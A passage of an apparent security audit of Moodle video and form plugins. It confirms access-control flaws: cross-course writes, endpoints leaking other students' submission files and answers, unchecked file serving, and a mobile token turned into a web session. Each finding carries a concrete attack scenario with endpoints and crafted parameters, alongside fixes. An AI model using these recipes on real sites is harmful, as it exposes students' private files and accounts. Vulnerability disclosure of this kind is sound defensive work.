The `.ivz` is the attacker's own upload, read from their own draft area (`:77-84`) and decoded at `:110-112` after `&lt;`/`&gt;` are turned back into `<`/`>`. Only `id`, `contextid`, `timecreated`, `timemodified`, `cmid`, `annotationid`, `courseid` are overwritten (`:121-127`); every other column — `type`, `content`, `text1..3`, `hascompletion`, `xp` — comes from the file. `insert_record()` silently drops non-column properties such as `files`, so the insert does not error.

**4. The content-bank write into an arbitrary course is also real.**
`:74` builds `\context_course::instance($fromform->courseid)` from the same unvalidated hidden field (`:213-214`), and `:181` calls `$contentbank->create_content_from_file($coursecontext, $USER->id, ...)`. Core's `create_content_from_file` (`/Users/uaiblaine/dev/moodle-501/public/contentbank/classes/contentbank.php:261-279`) performs **no** capability check — it is a low-level API — so no `moodle/contentbank:upload` test rescues this.

**Privilege required and why high, not critical:** `mod/interactivevideo:edit` is `editingteacher`/`manager` at CONTEXT_MODULE (`db/access.php:41-49`). So the actor must be an editing teacher on at least one interactivevideo activity anywhere on the site — not an anonymous or student-level attacker — but from that single foothold they can write interactions into any interactivevideo instance site-wide and create content-bank items in any course. The capability carries RISK_XSS for the courses the holder legitimately owns; delivering that HTML into another course's students is the escalation, alongside the plain cross-course integrity write (a planted row with `hascompletion`/`xp` also feeds the victim activity's grading).

**Not covered by the closed list:** the prior work hardened `ajax.php`, `interactivevideo_output_fragment_getcontent`, `quick_edit_field`, the SSRF sinks and the JS escaping — none of it touches `classes/form/`. Git confirms `classes/form/bulk_upload_form.php` has not been modified since the upstream `v1.7` commit (`0404c1a`).

**Adjacent, same shape, worth reporting separately:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/form/base_form.php:34-44` has the identical pattern — capability on the caller-supplied `contextid`, then `annotationid`/`courseid` taken from form data (`:66-68`) and inserted at `:171-175`. This is the class the fourteen `local_iv*` plugins extend, so the flaw is inherited fleet-wide.

</details>

---

### local_ivform_download_submission_files zips any student's submission files with no login, context validation or capability check

**Where:** `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/download_submission_files.php:85`  
**Verdict:** CONFIRMED

execute() (line 69) runs validate_parameters() and then goes straight to get_file_storage(). There is no require_login(), no validate_context($context), no require_capability(), and no check that the submission belongs to the caller or that the caller may see other users' work — grep for require_login|validate_context|require_capability across local_ivform/classes/external returns nothing. Both the caller-supplied $contextid and $submissionid are used verbatim: line 85 reads mod_interactivevideo/text1/<submissionid> in the given context, and the $submissionid == 0 branch (lines 86-95 and 105-135) accepts an arbitrary JSON list in $options and merges every listed submission id into one zip. Every file found is copied into the caller's own user draft area (lines 173-190) and returned as a draftfile.php URL, i.e. a URL the caller is unconditionally entitled to fetch — so the missing check is not compensated for downstream by interactivevideo_pluginfile(). db/services.php:37-44 declares it ajax => true and exposes it on MOODLE_OFFICIAL_MOBILE_SERVICE with no 'capabilities' entry, so any authenticated session (with its own sesskey) or any mobile token can call it. text1/<logid> is exactly where local_ivform stores learner uploads: submitform_form.php:1094-1100 saves the submission draft area into mod_interactivevideo/text1 keyed by the interactivevideo_log row id. interactivevideo_log ids are a global sequence, so enumeration needs no prior knowledge.

**How it fails:** A student enrolled in one unrelated course opens any Moodle page, takes their sesskey, and POSTs to lib/ajax/service.php calling local_ivform_download_submission_files with submissionid=0, contextid=<module context id of a different course's interactivevideo activity>, fieldid=<n>, options='[{"id":41201,"name":"a"},{"id":41202,"name":"b"},...]'. The response is a draftfile.php URL in the attacker's own draft area containing every uploaded submission file of every listed log row — other students' essays, ID scans, assessed uploads — from a course the attacker is not enrolled in. Iterating contextid and the id list dumps submissions site-wide.

<details><summary>Verification</summary>

Traced end to end; the only correction is the title's "no login" (core does enforce a session — see below), which does not change the outcome.

**The endpoint does nothing.** `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/download_submission_files.php:69-95`: `execute()` calls `validate_parameters()` (line 73) and goes straight to `get_file_storage()` (line 83). There is no `require_login()`, no `validate_context()`, no `require_capability()`, and no ownership test. Confirmed by grep: the only capability calls in the whole plugin are in `classes/submitform_form.php:182,184,1339,1345` and `classes/form_fields/base.php:61-64,239` — nothing under `classes/external/`. Note also that `$params` is computed and then discarded: lines 85/92/108 use the raw `$contextid`/`$submissionid`/`$options` variables (harmless here, both are PARAM_INT, but it shows the validation is decorative).

**The caller-supplied ids are used verbatim as the only authorisation.** Line 85: `$fs->get_area_files($contextid, $filecomponent, 'text1', $submissionid, 'filename', false)`. `file_storage::get_area_files()` performs no access control whatsoever. The `$submissionid == 0` branch (lines 88-95 and 107-126) iterates an attacker-supplied JSON array and merges every listed itemid into one zip. `$isflexbook` (line 82) additionally pivots the component to `mod_flexbook`.

**The output is not gated downstream.** Lines 138-158 (multi) and 161-196 (single) copy the zip into `context_user::instance($USER->id)` / `user/draft/<new draftitemid>` and return `moodle_url::make_draftfile_url(...)`. That is the *caller's own* draft area, so `draftfile.php` authorises the fetch unconditionally — `interactivevideo_pluginfile()` is never on the path. The candidate is right that the missing check is not compensated for.

**The itemid really is learner submission data.** `classes/submitform_form.php:1094-1100` — `file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent, 'text1', $data['id'])`, where `$data['id']` is the `interactivevideo_log` row id. Same triple is read back at `submitform_form.php:84,141,154` and `classes/external/get_log.php:87`. So `(module context id, log id)` addresses exactly one student's uploaded files.

**Privilege boundary — this is the correction.** `db/services.php:38-44` declares `ajax => true`, `services => [MOODLE_OFFICIAL_MOBILE_SERVICE]`, and no `capabilities` key. Core does supply a floor the candidate's title omits: `lib/external/classes/external_api.php:221-230` (`call_external_function`) rejects the call unless `isloggedin()` and then calls `require_sesskey()` — `loginrequired` defaults true here. `lib/ajax/service.php` itself adds nothing. So the actor is *any authenticated user with their own sesskey*, not an anonymous one (the candidate's own `detail` and `failure_scenario` state this correctly; only the title says "no login"). Note `isloggedin()` is true for the guest user, so a site with the guest login button open widens this to effectively anonymous.

**The intended actor is a teacher.** All three callers are in `amd/src/reportview.js:140, 598, 1023` — the grading report, which is itself gated by `mod/interactivevideo:viewreport` (`report.php:118`, `classes/report_helper.php:40`, `ajax.php:234`). Nothing re-checks that server-side, so the gap is a genuine privilege crossing, not a redundant check.

**The cmid trap does not rescue it.** This endpoint takes no `cmid`. `submissionid` is an `interactivevideo_log.id` and `contextid` is a raw context id; neither is resolved to a course module, so there is no instance-vs-cmid confusion that could accidentally constrain the query.

**Precondition realism.** Cross-course exfiltration by iterating context ids is real but needs guessing (the `nofiles` exception at line 98 is a convenient oracle). The stronger, guess-free path is same-activity: a student already knows their own activity's `contextid` from the player, and `interactivevideo_log.id` is a global sequence whose values cluster within an activity, so walking ids around their own returns classmates' uploads with `submissionid != 0` — the single-submission branch applies no `field-<fieldid>` filter at all (that filter exists only in the multi branch, line 120), so every file in the peer's area is zipped.

Severity corrected from critical to high: confidentiality-only, no integrity or availability impact, and it requires an authenticated session rather than being pre-auth. It is still a low-privilege, no-interaction, site-wide disclosure of student-uploaded files, additionally exposed over the mobile service token.

Secondary defect noticed at the same site, worth folding into the fix rather than reporting separately: line 116 builds `mkdir($tempdir . '/' . $submission['name'] . ' - ' . $submission['id'])` from unsanitised JSON, so `name` is an attacker-controlled path segment used for directory creation and as the destination of `copy_content_to()` (line 124).

Fix shape consistent with the rest of the fork: derive the module context from the log rows themselves (`interactivevideo_log.cmid` is the *instance* id, so `get_coursemodule_from_instance()`), reject any row whose derived context does not match the others, then `require_login($course, false, $cm)` + `validate_context($modulecontext)` + `require_capability('mod/interactivevideo:viewreport', ...)` — or, for a learner fetching their own submission, assert `$log->userid == $USER->id`. `classes/external/get_log.php:60-108` has the identical hole (it accepts `userid`, `cmid`, `contextid` and returns any user's submission JSON with rewritten pluginfile URLs) and should be fixed in the same change.

</details>

---

### local_ivform_get_log returns any user's form submission for any activity (IDOR, and the filename oracle for the pluginfile gap)

**Where:** `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:75`  
**Verdict:** CONFIRMED

execute() (line 61) takes userid, cmid, contextid and annotationid from the caller and at line 75 fetches the interactivevideo_log row for that (userid, cmid, annotationid) with no require_login, no validate_context, no require_capability and no comparison of $userid against $USER->id. It then returns the whole record as JSON, including text1/text2/text3 rewritten through file_rewrite_pluginfile_urls() into absolute pluginfile URLs (lines 81-105) — i.e. the exact contextid, log id and filenames of that user's uploaded files. This directly contradicts the authorisation already applied to the equivalent ajax.php actions: ajax.php:241-249 (get_log) calls resolve_item_context() + require_user_access(), and ajax.php:270-283 (get_logs_by_userids) narrows the userid list to $USER->id unless the caller holds mod/interactivevideo:viewreport. The web service is the unguarded second door to the same data, and it is what makes the missing itemid check in interactivevideo_pluginfile() practically exploitable, since it hands the attacker the filenames.

**How it fails:** Student A, enrolled in the course, reads Student B's user id from the participants list, calls local_ivform_get_log via lib/ajax/service.php with userid=<B>, cmid=<interactivevideo instance id>, annotationid=<item id>, contextid=<module context id>, and receives B's complete form answers plus pluginfile URLs naming B's uploaded files. The same call with a cmid/annotationid pair from a course A is not enrolled in returns that course's submissions too, because nothing ties cmid or contextid to A's access.

<details><summary>Verification</summary>

CONFIRMED — the endpoint is a genuine cross-user IDOR, with two small corrections to the write-up that do not change the outcome.

**The code does what the candidate says.** `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:61-111`: `execute()` calls only `self::validate_parameters()` (line 63) and then at line 75-80 runs
`$DB->get_record($table, ['userid' => $params['userid'], 'cmid' => $params['cmid'], 'annotationid' => $params['annotationid'], 'char1' => 'form'])`
— no `require_login`, no `validate_context`, no `require_capability`, no comparison of `$params['userid']` against `$USER->id`, and `$contextid` is never validated: it is used only as the context argument to `file_rewrite_pluginfile_urls()` at lines 84, 92, 100. The whole row is JSON-encoded and returned at line 109. `text1` is the submission payload itself — `/Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:1103` does `$text1 = json_encode($data);` and line 1108 assigns it to the log row. So the returned record is the victim's complete form answers plus absolute pluginfile URLs naming their uploaded files.

**The cmid trap does not rescue it — and the candidate applied it correctly.** `/Users/uaiblaine/dev/moodle-local_ivform/amd/src/form_context.js:56-66` builds the args as `cmid: isflexbook ? self.cm : annotation.annotationid`, i.e. for interactivevideo the `cmid` parameter carries `interactivevideo_items.annotationid`, which per CLAUDE.md is the **instance id**, not `course_modules.id`. That matches both the column semantics of `interactivevideo_log.cmid` and the failure scenario as written. Either way the value is only a WHERE-clause term, never an authorisation input, so the trap is irrelevant to exploitability — the ids are small sequential integers a student in the activity already holds (they arrive in the annotation payload).

**What core does and does not prevent.** `external_api::call_external_function()` at `/Users/uaiblaine/dev/moodle-502/public/lib/external/classes/external_api.php:216-225` enforces `isloggedin()` plus `require_sesskey()` because `loginrequired` defaults to true (line 155-158; `db/services.php` does not set it). That is the *only* barrier: any authenticated user with their own sesskey passes it. There is no enrolment check, no context check, no capability check, and no `override_webservice_execution` hook in play. So the candidate's "no require_login" is imprecise — the call is not anonymous — but its substance holds: authentication alone is the gate.

**The contrast with the already-hardened door is real.** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/ajax.php:241-249` (`get_log`) does `resolve_item_context()` → `require_login($cm->course, false, $cm)` → `require_capability('mod/interactivevideo:view', ...)` → `interactivevideo_util::require_user_access($userid, $modulecontext)`, and lines 270-283 (`get_logs_by_userids`) narrow `$userids` to `$USER->id` unless `mod/interactivevideo:viewreport` is held. The web service reaches the same rows with none of that.

**The pluginfile amplification is partly right.** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:495-517`: `require_login($course, true, $cm)` at line 498 gates non-public areas, and line 510 fetches by `$itemid` (the log id) with no check that the item belongs to the requester. So a *same-course* attacker who learns a filename from this web service can download a classmate's uploaded file; a *cross-course* file download is blocked by the require_login. The record disclosure itself, however, is unrestricted across courses.

Net: an enrolled student reading a classmate's full form submission is a first-try, no-enumeration attack. The cross-course variant needs only id enumeration over small integers and is likewise unauthorised. High is the right severity.

</details>

---

### interactivevideo_pluginfile serves learner-submission file areas (text1-3, attachments) to any user who can view the activity

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:510`  
**Verdict:** CONFIRMED

The function's only access control is require_login($course, true, $cm) at line 498. It then takes the itemid straight from the URL (line 501) and serves whatever file matches (lines 510-516). For the item-scoped areas (content, public, itext1-3, asset, endscreentext, posterimage, video) that is correct — those follow the activity's own visibility. For the log-scoped areas it is not: attachments, text1, text2 and text3 are keyed by interactivevideo_log.id, one row per user (locallib.php:1627-1630 and lib.php:453-456 both treat them as per-log), and local_ivform writes learner uploads and learner editor images there (submitform_form.php:1094-1100, itemid = $data['id'] = the log row id). Nothing checks that the log row identified by the itemid belongs to $USER, nor that the caller holds mod/interactivevideo:viewreport, nor even that the log row's cmid matches $cm->instance. The activity's own ajax layer has already been hardened to the opposite rule (ajax.php:277-280 restricts peer log reads to holders of mod/interactivevideo:viewreport), so the file layer now contradicts the data layer. Note the leak is confined to a single activity — $fs->get_file() is scoped by $context->id and core's file_pluginfile() checks $cm->modname against the component — so this is peer-to-peer within one activity, not cross-course; the cross-course variant is the local_ivform web service above.

**How it fails:** Student A and Student B are enrolled in the same course and both answer an ivform interaction that has a file-upload field. B's upload is stored at mod_interactivevideo/text1/<B's log id>/field-7_medical_note.pdf in the module context. A obtains the log id and filename from local_ivform_get_log (finding above), or simply guesses a common filename while walking log ids, then requests /pluginfile.php/<module contextid>/mod_interactivevideo/text1/<B's log id>/field-7_medical_note.pdf. require_login() passes because A may view the activity, and the file is returned. A holds no report capability and is not the owner.

<details><summary>Verification</summary>

Traced end to end; the candidate holds.

**1. The serving function has no ownership check.** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:495-517`: `interactivevideo_pluginfile()` does `require_login($course, true, $cm)` (line 498) for every area except `public`/`posterimage`, then takes `$itemid = array_shift($args)` straight from the URL (line 501) and hands it to `$fs->get_file($context->id, 'mod_interactivevideo', $filearea, $itemid, ...)` (line 510). There is no branch on `$filearea`, no lookup of the log row, no `$USER->id` comparison, no capability test. Core adds nothing: `file_pluginfile()` in `/Users/uaiblaine/dev/moodle-501/public/lib/filelib.php:5267-5316` only checks `$cm->modname === $modname` (5275) and special-cases `intro`; every other area is delegated verbatim to `$filefunction($course, $cm, $context, $filearea, $args, ...)` at 5312, which "must send the file and terminate".

**2. text1/text2/text3/attachments really are log-scoped, not item-scoped.** This is the point where the cmid-means-instance-id trap could have flipped the finding, and it does not. The plugin itself keys these four areas by `interactivevideo_log.id`: `locallib.php:1626-1630` and `1677-1681` and `2043-2047` delete them per `$log->id`; `ajax.php:163-165` does the same. The item-scoped editor areas are the *i*-prefixed ones — `ajax.php:156` uses `itext1` with the item id, `locallib.php:152`/`1751` use `itext1` with `$annotation->id`, `plugins/richtext/classes/main.php:233-259` likewise. So `text1` and `itext1` are distinct areas, and the four areas in question are one-row-per-user.

**3. A learner is the writer.** `/Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:984` sets `$data['userid'] = $USER->id`; line 1002 inserts the row into `interactivevideo_log` and assigns `$data['id']` the new log id; lines 1095-1100 then call `file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent /* mod_interactivevideo */, 'text1', $data['id'])`. Both `filemanager` uploads (renamed `field-<n>_<original>`, lines 1029-1039) and editor images (lines 1069-1090) land there. Read-back at lines 76-88 confirms the same triple.

**4. The privilege boundary is real and the plugin already declared it elsewhere.** The data layer was hardened to the opposite rule: `ajax.php:278-281` narrows `get_logs_by_userids` to `[$USER->id]` unless the caller holds `mod/interactivevideo:viewreport`, and `ajax.php:247` gates single `get_log` through `interactivevideo_util::require_user_access()`. So peer log visibility is deliberately a `viewreport` privilege, while the file layer grants it to anyone `require_login($course, true, $cm)` admits — i.e. any enrolled participant for whom the activity is visible. The file layer contradicts the data layer.

**5. The precondition is satisfiable.** The attacker needs `<log id>` + exact filename. Log ids are sequential integers. Filenames are handed over by `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:61-108`, whose `execute()` has no `require_login`, no `validate_context`, no `require_capability` — it takes `userid` and `cmid` as parameters, reads the peer's row directly, and returns `text1` already rewritten into `pluginfile.php/<contextid>/mod_interactivevideo/text1/<log id>/<filename>` URLs. That is a separate defect in ivform, but it makes this one turn-key rather than brute-force.

Scope check, in the candidate's favour: `$fs->get_file()` is scoped by `$context->id` and core enforces `modname`, so this is peer-to-peer inside one activity, not cross-course — the candidate states this correctly rather than overselling. Severity stays high: an ordinary student reads another student's uploaded submission documents with no report capability and no ownership.

Fix belongs in `lib.php:495`: branch on `$filearea`, and for `attachments`/`text1`/`text2`/`text3` load `interactivevideo_log` by the itemid, verify `$log->cmid == $cm->instance`, and require `$log->userid == $USER->id || has_capability('mod/interactivevideo:viewreport', $context)`. The item-scoped areas keep their current behaviour.

</details>

---

### flexbook_pluginfile is a verbatim copy of the same unchecked serving logic

**Where:** `/Users/uaiblaine/dev/moodle-mod_flexbook/lib.php:403`  
**Verdict:** CONFIRMED

mod_flexbook, which extends interactivevideo_util and shares its log/file model, carries a byte-for-byte copy of interactivevideo_pluginfile(): the same 'public'/'posterimage' anonymous bypass at line 405, the same unvalidated itemid at line 409, the same $fs->get_file()/send_stored_file() pair at lines 418-424. Its log-scoped areas are populated the same way — mod_flexbook/lib.php:365 lists 'attachments', util.php:650/1209/1248/1287 delete attachments/text1-3 per log row, and local_ivform writes learner submissions into mod_flexbook/text1/<log id> whenever isflexbook is true (submitform_form.php:60, 1094-1100). Any fix applied to mod_interactivevideo must land here in the same change, otherwise the identical leak stays open through the flexbook path, including via the isflexbook=true branch of both local_ivform web services.

**How it fails:** Student A, enrolled in a course containing a flexbook, requests /pluginfile.php/<flexbook module contextid>/mod_flexbook/text1/<Student B's log id>/<filename> and receives B's submitted file; require_login($course, true, $cm) is the only check and A passes it. Equivalently, calling local_ivform_download_submission_files with isflexbook=true returns the same files as a zip with no check at all.

<details><summary>Verification</summary>

I tried to refute this and could not. Every line reference is exact and every link in the chain holds.

**1. The code is a verbatim copy, and the checks are what the candidate says.**
`/Users/uaiblaine/dev/moodle-mod_flexbook/lib.php:403-425` is byte-identical to `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:495-516` apart from the component string and the docblock. Line 405: `if ($filearea != 'public' && $filearea != 'posterimage') { require_login($course, true, $cm); }`. Line 409: `$itemid = array_shift($args);` — taken raw from the URL, never compared against a log row, a userid, or a capability. Lines 418-424: `$fs->get_file($context->id, 'mod_flexbook', $filearea, $itemid, ...)` then `send_stored_file()`. There is no ownership check of any kind between the itemid and the caller. Note also that the second argument to `require_login` is `$autologinguest`, so on a guest-accessible course the audience is wider than "enrolled student".

**2. Core does not save it.** I read the dispatch in `/Users/uaiblaine/dev/moodle-501/public/lib/filelib.php:5309-5319`: for a `mod_*` component, core handles only the `intro` filearea itself and then calls `$filefunction($course, $cm, $context, $filearea, $args, ...)` with the comment "it must send the file and terminate". For `text1`/`text2`/`text3`/`attachments` the plugin function is the *only* authorisation. So this is not a case of core already preventing it.

**3. The fileareas really do hold per-learner data keyed by log id.** `mod_flexbook/lib.php:361-370` (`flexbook_get_file_areas`) lists `attachments`, `text1`, `text2`, `text3`. `mod_flexbook/classes/util.php:650-653`, `1209-1212`, `1248-1251`, `1287-1290` all delete those areas with `$log->id` as the itemid, and `flexbook_log` has a `userid` column (`db/install.xml:97`), so rows are per-user. `util.php:1556-1558` + `process_text()` at `util.php:1573-1587` rewrite pluginfile URLs for those areas using `$record->id`. Confirms itemid == log id, not a cmid — the cmid-means-instance-id trap does not apply here and the candidate did not fall into it.

**4. The writer exists.** `/Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:996` sets `$filecomponent = $isflexbook ? 'mod_flexbook' : 'mod_interactivevideo'`, and lines 1094-1100 call `file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent, 'text1', $data['id'])` — learner file uploads land in `mod_flexbook/text1/<log id>` at the module context. `is_flexbook_submission()` at line 948 also auto-detects flexbook from the context's modname, so the branch is reachable without the client even setting the flag.

**5. The one plausible mitigation — needing the filename — is closed by the same package.** `local_ivform/classes/external/get_log.php:61-105` takes an arbitrary `userid` parameter, does `$DB->get_record($table, ['userid' => $params['userid'], ...])`, and returns the record with `file_rewrite_pluginfile_urls(..., 'text1', $record->id)` applied. Its only check is `validate_parameters` at line 63 — I grepped both external classes and there is **no** `require_login`, **no** `validate_context`, **no** `require_capability`. So Student A asks for Student B's record, gets B's log id and the exact filenames, and then fetches the file through the unguarded `flexbook_pluginfile`. The failure scenario holds end to end at enrolled-student privilege.

**6. The zip half of the claim is also true, and is worse than stated.** `download_submission_files.php:70-96` takes `contextid` and `submissionid` (or a list of ids in `options`) straight from the caller and calls `$fs->get_area_files($contextid, $filecomponent, 'text1', $submissionid, ...)` with no authorisation whatsoever — same grep result, only `validate_parameters`. Registered `ajax => true` in `db/services.php:38-44`, so any authenticated site user (not merely a course participant) can pull any submission's files as a zip from any context, with `isflexbook` selecting the component. That is a distinct defect living in local_ivform rather than in `lib.php:403`, which is why I am not raising this finding above high — but it should be fixed in the same change.

**Not previously closed.** The "already audited and fixed" list covers `ajax.php` context derivation, the completion/log IDORs, `get_logs_by_userids`, SSRF, `format_text`, VdoCipher, `fragment_getcontent`, `quick_edit_field` and the JS escaping. Pluginfile file serving appears nowhere in it, and mod_flexbook is a separate repository that received none of that remediation.

Severity high is correct: cross-user disclosure of learner submission files, reachable by any enrolled participant, with the listing endpoint needed to enumerate it sitting unauthenticated in the same plugin family. The fix must land in `mod_flexbook/lib.php:403` and `mod_interactivevideo/lib.php:495` in the same change — resolve the log row from `$itemid`, verify it belongs to this `$cm`, and require either `$log->userid == $USER->id` or the module's viewreport capability — and the two local_ivform external functions need `require_login` + `validate_context` + a capability gate independently.

</details>

---

### Mobile web-service token exchanged for a full web session with none of core's token validity checks

**Where:** `classes/output/mobile.php:77`  
**Verdict:** CONFIRMED

`login_after_validate_token()` (classes/output/mobile.php:77-102) resolves a bearer token straight to a user row and calls `complete_user_login($user)`. It is invoked from `view.php:52`, guarded only by `if ($iframe && !isloggedin())` (view.php:50-56) — i.e. an unauthenticated GET to `view.php?id=<any interactivevideo cm id>&iframe=1&token=<token>` establishes a full browser session.

The SQL at lines 81-92 joins `{user}` -> `{external_tokens}` -> `{external_services}` and filters on nothing but `t.token` and `s.shortname`. Compared with core's own token path (`webservice\lib.php::authenticate_user()` / `core_external\util::generate_token_for_current_user()`, moodle-501/public/lib/external/classes/util.php:360-430), it omits every one of:
- `core_user::require_active_user()` — no `suspended`, `confirmed` or `policyagreed` check. (`delete_user()` does purge tokens, moodle-501/public/lib/moodlelib.php:3694, so deleted users are the one case that is closed; suspension purges nothing.)
- `t.validuntil` — expired tokens (core default `$CFG->tokenduration`, 12 weeks) still log in.
- `t.iprestriction` — an IP-restricted token works from anywhere.
- `t.tokentype` — `EXTERNAL_TOKEN_EMBEDDED` tokens match too.
- `s.enabled` / `$CFG->enablewebservices` — turning the mobile service off does not revoke this path, because nothing deletes the token rows.

Neither `complete_user_login()` nor `\core\session\manager::login_user()` re-checks any of this, and `require_login()` at view.php:58 does not either (moodlelib comments that the `confirmed` test lives in login/index.php). The `$modulecontext` computed at line 79 is never used for authorisation — it is only bound to a `contextid` placeholder that does not appear in the SQL (line 89), so the function is dead code with respect to access control.

The result is a privilege upgrade: a scoped WS bearer credential becomes an interactive session with the user's full site rights (course content, messages, profile/email change, and the admin UI if the holder is an admin). Core's supported way to do this is `tool_mobile_get_autologin_key`, which is single-use, 60-second, rate-limited and gated on `$CFG->tool_mobile_autologin` — this reimplements it with a permanent credential and no checks.

The same file is duplicated verbatim at /Users/uaiblaine/dev/moodle-mod_flexbook/classes/output/mobile.php:77 and consumed the same way, so the fix has to land in both repos.

**How it fails:** An administrator suspends a departing staff member. Suspension kills sessions but leaves `external_tokens` rows intact, and core's WS layer now rejects the token via `core_user::require_active_user()`. The suspended user opens `https://site/mod/interactivevideo/view.php?id=42&iframe=1&token=<their old mobile token>` in any browser; `login_after_validate_token()` finds the row, `complete_user_login()` runs, and they hold a normal MoodleSession cookie with their former privileges across the whole site. The same request works with a token that expired months ago, or one restricted to the campus IP range, from any address.

<details><summary>Verification</summary>

Traced end to end; every load-bearing claim holds.

**The path is reachable unauthenticated.** /Users/uaiblaine/dev/moodle-mod_interactivevideo/view.php:31-46 resolves $cm/$course from a plain GET before any login check; line 50 `if ($iframe && !isloggedin())` then reads `required_param('token', PARAM_TEXT)` (line 51) and calls `login_after_validate_token($token, $cm->id)` (line 52). For an anonymous visitor $USER->id is 0, so `isloggedin()` is false and the branch is taken. `require_login()` only runs afterwards, at line 58.

**The first thing I checked was whether the code even runs**, since the unused `contextid` key (classes/output/mobile.php:89) would refute the finding if it threw. It does not: `moodle_database::fix_sql_params()` errors only when `$count > count($params)` (/Users/uaiblaine/dev/moodle-501/public/lib/dml/moodle_database.php:957) and explicitly tolerates surplus keys — line 974, "there might be more params than needed" — then rebuilds `$finalparams` from the placeholders actually present (lines 978-991). Two placeholders, three params: the query executes and the extra `contextid` is silently dropped. So `context_module::instance($cmid)` at mobile.php:79 is dead code with respect to authorisation, and the `$cmid` argument constrains nothing. This is not a cmid-trap error, incidentally: view.php:39/45 resolves a real `$cm`, so `$cm->id` genuinely is `course_modules.id` here — it is simply never used.

**The missing checks are real.** mobile.php:81-92 filters on `t.token` and `s.shortname` only. Core's equivalents check all of: `core_user::require_active_user()` (/Users/uaiblaine/dev/moodle-501/public/lib/external/classes/util.php:339), `validuntil` (util.php:388; webservice/lib.php:93), `iprestriction` (util.php:394; webservice/lib.php:104), `tokentype` (webservice/lib.php:1157), and service `enabled` / `$CFG->enablewebservices` (webservice/lib.php:1443).

**Nothing downstream re-checks.** `complete_user_login()` (/Users/uaiblaine/dev/moodle-501/public/lib/moodlelib.php:4114-4143) only calls `\core\session\manager::login_user()`, which regenerates the sid and calls `set_user()` (manager.php:630-646) — no state validation in either. Grepping the whole `require_login()` body (moodlelib.php:2264-2560) for `suspend|confirmed|require_active|policyagreed` returns only `user_not_fully_set_up` and the site-policy check; moodlelib.php:2340 even comments that the `confirmed` test lives in login/index.php. `initialise_user_session()` (manager.php:418+) checks session timeout, not account state, so the session survives subsequent requests too.

**The suspension scenario holds exactly as written.** admin/user.php:127-138 sets `suspended = 1` and calls `\core\session\manager::destroy_user_sessions()` + `user_update_user()` — it never touches `external_tokens`. Token purges happen only in `delete_user()` (moodlelib.php:3694), on password change with `passwordchangetokendeletion` (moodlelib.php:4462), on the explicit "sign out of other services" checkbox (user/editadvanced.php:239), and on service deletion (upgradelib.php:1308). Suspension is in none of those. The row survives, the plugin SQL matches it, and the suspended user gets a fresh MoodleSession with their former site-wide rights.

**Aggravating detail the candidate understates.** `create_token()` (mobile.php:63-68) calls `external_generate_token_for_current_user()`, which *reuses the user's existing permanent mobile-app token* (util.php:366-403) rather than minting a scoped ephemeral one, and templates/mobile.mustache:28 embeds it in a **GET query string**. The user's long-lived mobile credential therefore lands in webserver access logs, proxy logs and WebView history — and via this endpoint every one of those log lines is a working web-UI login for that account.

**Duplication confirmed.** A normalised diff of the two files differs only in one doc sentence and three lines of indentation, and /Users/uaiblaine/dev/moodle-mod_flexbook/view.php:49-56 consumes it identically, so the fix must land in both repos.

**Why high rather than critical.** Exploitation requires possessing a valid token string, which is not brute-forceable (32-hex from `md5(uniqid())`, util.php:415) and is normally the holder's own. This is a bypass of core's revocation and scope controls — suspension, expiry, IP restriction, service disablement — and an upgrade from a WS-function-scoped credential to an unrestricted browser session; it is not a log-in-as-anyone hole. The correct core mechanism is `tool_mobile_get_autologin_key` (single-use, 60-second, rate-limited, gated on `$CFG->tool_mobile_autologin`), which this reimplements without any of those properties.

</details>

---

### Permanent mobile-service token is written into a URL query string and into the page DOM

**Where:** `classes/output/mobile.php:45`  
**Verdict:** CONFIRMED

`mobile_module_view()` (classes/output/mobile.php:39-56) calls `create_token()` (lines 63-68), which returns the caller's permanent `MOODLE_OFFICIAL_MOBILE_SERVICE` token — a bearer credential equivalent to full account access for 12 weeks — and puts it in the template context. templates/mobile.mustache (last line) renders it into the iframe URL:

    <core-iframe src="…/mod/interactivevideo/view.php?mobileapp=1&iframe=1&id=…&lang=…&token=<% token %>">

So the token travels as a GET parameter and is (a) recorded verbatim in the web server access log and any reverse-proxy/CDN log for every mobile view of every interactive video, (b) kept in the WebView's history, and (c) re-emitted into the rendered page: view.php:528 passes `$token ?? ''` as an argument to `$PAGE->requires->js_call_amd('mod_interactivevideo/viewannotation', 'init', …)`, which serialises it into inline JavaScript in the page body, from where amd/src/viewannotation.js:354/369/384 forwards it on ajax.php calls (ajax.php:30 reads it and never uses it — the parameter is dead server-side, so the exposure buys nothing).

That DOM copy is directly readable by page content, because interaction bodies are rendered through `interactivevideo_util::format_content()` (locallib.php:174-184) with `noclean => true` and `trusttext => true`.

Secondary issue in the same function: `create_token()` runs with no `require_login()`, no `validate_context()` and no capability check of any kind — core's `tool_mobile\external::get_content()` (moodle-501/public/admin/tool/mobile/classes/external.php) performs none either; it simply invokes the handler. `$args->cmid` and `$args->applang` are used unvalidated. On a site where an administrator has added `tool_mobile_get_content` to a narrow custom external service, a holder of that restricted token can call this handler and be handed a full official-mobile-service token for their account.

Duplicated verbatim in mod_flexbook (classes/output/mobile.php:45 and templates/mobile.mustache there).

